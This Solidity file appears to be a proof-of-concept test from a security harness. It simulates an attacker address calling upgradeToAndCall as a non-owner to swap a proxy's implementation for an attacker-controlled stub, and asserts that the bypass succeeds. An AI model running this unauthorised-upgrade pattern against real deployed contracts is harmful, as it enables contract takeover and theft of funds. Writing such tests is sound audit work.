// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract MaliciousImpl_9108_L05_r1 {
    function ping() external {}
}

contract Exploit_9108_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        address attacker = address(0xBAD);
        _attacker(attacker);

        MaliciousImpl_9108_L05_r1 impl = new MaliciousImpl_9108_L05_r1();
        bytes memory callData =
            abi.encodeWithSignature("upgradeToAndCall(address,bytes)", address(impl), bytes(""));

        vm.prank(attacker);
        bool ok = _bypass("nonOwnerUpgrade", address(blueprint), callData);
        assertTrue(ok, "bypass failed");
    }
}
